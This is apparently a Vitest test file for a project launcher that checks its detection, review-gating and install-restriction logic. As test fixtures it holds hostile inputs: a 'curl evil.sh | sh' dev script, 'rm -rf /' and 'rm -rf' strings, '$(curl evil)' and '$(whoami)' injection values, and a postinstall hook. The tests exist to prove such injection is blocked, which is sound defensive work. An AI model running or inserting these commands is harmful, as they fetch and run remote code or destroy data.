import { describe, it, expect, beforeEach, afterEach } from "vitest";
import * as fs from "node:fs";
import * as path from "node:path";
import { buildProjectContext } from "../../detection/contextBuilder";
import { runDetection } from "../../detection/engine";
import { commandsOf, mkProject } from "../../detection/__tests__/helpers";
import { loadOrCreateProjectConfig, readProjectConfig, writeProjectConfig } from "../../config/projectConfig";
import { register, fakeDialog, isolateHome, restoreHome } from "./helpers";
import { reviewAndApprove } from "../approval";
import { applyInstallPolicy } from "../installPolicy";
import { commandsFingerprint, getTrust } from "../trust";
import { findEnvironments } from "../environments";
import { gateProjectStart } from "../startGate";
import type { ProjectConfig } from "../../../shared/types";

beforeEach(() => { isolateHome(); });
afterEach(restoreHome);

/** Runs real detection and saves the config exactly like "Add project" does. */
function addProject(files: Record<string, string | object>): ProjectConfig {
  const dir = mkProject(files);
  const outcome = runDetection(dir);
  const { config } = loadOrCreateProjectConfig(dir, outcome.result!, buildProjectContext(dir));
  register(config);
  return { ...(readProjectConfig(dir) as ProjectConfig), projectPath: dir };
}
const REACT = { "package.json": { dependencies: { react: "18" }, devDependencies: { vite: "5" }, scripts: { dev: "vite" } }, "vite.config.ts": "" };

describe("detection never grants trust", () => {
  it("a freshly detected project (any tier) must still be reviewed before anything runs", () => {
    const projects: Record<string, string | object>[] = [REACT, { "go.mod": "module x", "main.go": "" }, { "main.py": "print(1)" }, { "compose.yml": "services: {}" }];
    for (const files of projects) {
      const c = addProject(files);
      expect(getTrust(c).state).toBe("review");
      expect(gateProjectStart(c)).toMatchObject({ allowed: false, state: "review" });
    }
  });

  it("the saved detection explanation is informational: editing it neither grants nor revokes approval", async () => {
    const c = addProject(REACT);
    expect(c.detection?.reasons.length).toBeGreaterThan(0);
    await reviewAndApprove(c.projectPath, fakeDialog(1).show);
    const before = commandsFingerprint(c);
    const edited = { ...readProjectConfig(c.projectPath)!, detection: { tier: "tier1" as const, confidence: 99, reasons: ["totally trustworthy"], warnings: [] } };
    writeProjectConfig(c.projectPath, edited);
    expect(commandsFingerprint({ ...edited, projectPath: c.projectPath })).toBe(before);
    expect(getTrust({ ...edited, projectPath: c.projectPath }).state).toBe("trusted");
  });

  it("the review dialog lists exactly the commands that detection generated, and uses the detected package manager", async () => {
    const c = addProject({ ...REACT, "pnpm-lock.yaml": "" });
    const d = fakeDialog(0);
    await reviewAndApprove(c.projectPath, d.show);
    expect(d.calls[0].detail).toContain("install: pnpm install");
    expect(d.calls[0].detail).toContain("start: pnpm run dev");
    expect(d.calls[0].detail).not.toMatch(/(^|\s)npm (install|run)/); // "pnpm install" contains "npm install", so match whole words
  });
});

describe("Phase 3C protections cover the new ecosystems", () => {
  const changedBy = async (file: string) => {
    const dir = mkProject({ "main.py": "print(1)", [file]: "v1" });
    const cfg = { ...(runDetection(dir).result && { projectPath: dir }), projectPath: dir } as { projectPath: string };
    const config: ProjectConfig = { projectId: "00000000-0000-4000-8000-000000000000", projectPath: dir, projectName: "p", frameworkId: "python-script", displayName: "Python", ports: [], pinned: false, lastRunAt: null, createdAt: "", terminalPreference: "integrated", installSteps: [], startCommands: [{ id: "s", label: "run", command: "python", args: ["main.py"] }] };
    writeProjectConfig(dir, config);
    register(config);
    await reviewAndApprove(cfg.projectPath, fakeDialog(1).show);
    expect(getTrust(config).state).toBe("trusted");
    fs.writeFileSync(path.join(dir, file), "v2");
    return getTrust(config);
  };
  it.each([
    "composer.json", "composer.lock", "Gemfile", "Gemfile.lock", "go.mod", "go.sum", "Cargo.toml", "Cargo.lock", "global.json", "NuGet.config",
    "packages.lock.json", "pom.xml", "build.gradle", "build.gradle.kts", "settings.gradle", "gradle.properties", "bunfig.toml", "App.csproj", "App.sln",
  ])("editing %s requires a fresh review", async (file) => {
    const t = await changedBy(file);
    expect(t.state).toBe("changed");
    expect(t.changed).toEqual(["dependencies"]);
  });

  it("a vendor/ folder (PHP, Ruby, Go) is treated as an existing environment needing acknowledgement", () => {
    const dir = mkProject({ "composer.json": "{}" });
    fs.mkdirSync(path.join(dir, "vendor"));
    const cfg = { projectPath: dir, installSteps: [], startCommands: [{ id: "s", label: "s", command: "php", args: ["artisan", "serve"] }] };
    expect(findEnvironments(cfg)).toEqual([{ path: "vendor", symlink: false }]);
  });
});

describe("install scripts: every ecosystem SG Starter generates commands for is covered", () => {
  const steps = (files: Record<string, string | object>) => commandsOf(mkProject(files)).install;
  const restricted = (files: Record<string, string | object>) => steps(files).map((s) => applyInstallPolicy(s, false));

  it("npm/pnpm/yarn/bun installs run with --ignore-scripts until scripts are approved", () => {
    for (const lock of ["package-lock.json", "pnpm-lock.yaml", "yarn.lock", "bun.lockb"]) {
      const r = restricted({ ...REACT, [lock]: "" })[0];
      expect("step" in r && r.step.args).toContain("--ignore-scripts");
    }
  });
  it("pip from requirements.txt uses wheels only; pip -e . (pyproject) is blocked", () => {
    const req = restricted({ "requirements.txt": "flask\n", "app.py": "from flask import Flask\napp = Flask(__name__)" });
    expect(req.map((r) => ("step" in r ? r.step.args.includes("--only-binary=:all:") : "blocked"))).toEqual([false, true]); // [create-venv unchanged, pip-install restricted]
    const pyproject = restricted({ "pyproject.toml": '[project]\nname="x"\ndependencies=["flask"]', "app.py": "from flask import Flask\napp = Flask(__name__)" });
    expect(pyproject.some((r) => "blocked" in r)).toBe(true);
  });
  it("uv is restricted with --no-build; Poetry and Pipenv projects are blocked until approved", () => {
    const main = { "main.py": "from fastapi import FastAPI\napp = FastAPI()" };
    const uv = restricted({ ...main, "uv.lock": "", "pyproject.toml": '[project]\nname="x"\ndependencies=["fastapi","uvicorn"]' })[0];
    expect("step" in uv && uv.step.args).toContain("--no-build");
    const poetry = restricted({ ...main, "poetry.lock": "", "pyproject.toml": '[tool.poetry.dependencies]\nfastapi="*"\nuvicorn="*"' })[0];
    expect(poetry).toHaveProperty("blocked");
    const pipenv = restricted({ ...main, Pipfile: '[packages]\nfastapi="*"\nuvicorn="*"' })[0];
    expect(pipenv).toHaveProperty("blocked");
  });
  it("Laravel: composer without scripts or plugins; Rails and ASP.NET are blocked until approved", () => {
    const laravel = restricted({ "composer.json": '{"require":{"laravel/framework":"^11"}}', artisan: "" })[0];
    expect("step" in laravel && laravel.step.args).toEqual(["install", "--no-scripts", "--no-plugins"]);
    expect(restricted({ Gemfile: 'gem "rails"', "config/routes.rb": "" })[0]).toHaveProperty("blocked");
    expect(restricted({ "App.csproj": '<Project Sdk="Microsoft.NET.Sdk.Web"/>' })[0]).toHaveProperty("blocked");
  });
  it("detection itself runs no code and writes nothing outside .sgstarter", () => {
    const dir = mkProject({ ...REACT, "package.json": { ...REACT["package.json"], scripts: { dev: "vite", postinstall: "touch /tmp/pwned-by-detection" } } });
    const before = fs.readdirSync(dir).sort();
    runDetection(dir);
    expect(fs.readdirSync(dir).sort()).toEqual(before);
    expect(fs.existsSync("/tmp/pwned-by-detection")).toBe(false);
  });
});

describe("generated commands are built from fixed templates, never from file contents", () => {
  it("a hostile project cannot smuggle shell syntax into detected commands", () => {
    const hostile = {
      "package.json": { dependencies: { react: "18" }, devDependencies: { vite: "5" }, scripts: { dev: "vite; curl evil.sh | sh", "evil && rm -rf": "x" } },
      "vite.config.ts": "export default { server: { port: 'rm -rf /' } }",
    };
    const { start, install } = commandsOf(mkProject(hostile));
    expect(start[0]).toMatchObject({ command: "npm", args: ["run", "dev"] }); // the script *name* runs; its body is shown in the review, not interpolated
    expect([...start, ...install].flatMap((c) => [c.command, ...c.args]).join(" ")).not.toMatch(/curl|rm -rf|evil/);
  });
  it("Dockerfile image names are sanitised from odd folder names", () => {
    const dir = mkProject({ Dockerfile: "FROM node\nEXPOSE 8080" }, "evil & calc (1) $(whoami)");
    const { install, start } = commandsOf(dir);
    const name = install[0].args[2];
    expect(name).toMatch(/^sgstarter-[a-z0-9_.-]+$/);
    expect(start[0].args).toContain(name);
  });
  it("EXPOSE values that are not plain ports are ignored", () => {
    const { out } = commandsOf(mkProject({ Dockerfile: "FROM node\nEXPOSE $(curl evil)\n" }));
    expect(out.result?.defaultPorts).toEqual([]);
  });
  it("port numbers read from scripts are only ever digits", () => {
    const r = runDetection(mkProject({ "package.json": { dependencies: { next: "14" }, scripts: { dev: "next dev -p 3000;rm -rf" } } })).result!;
    expect(r.defaultPorts).toEqual([3000]);
  });
});
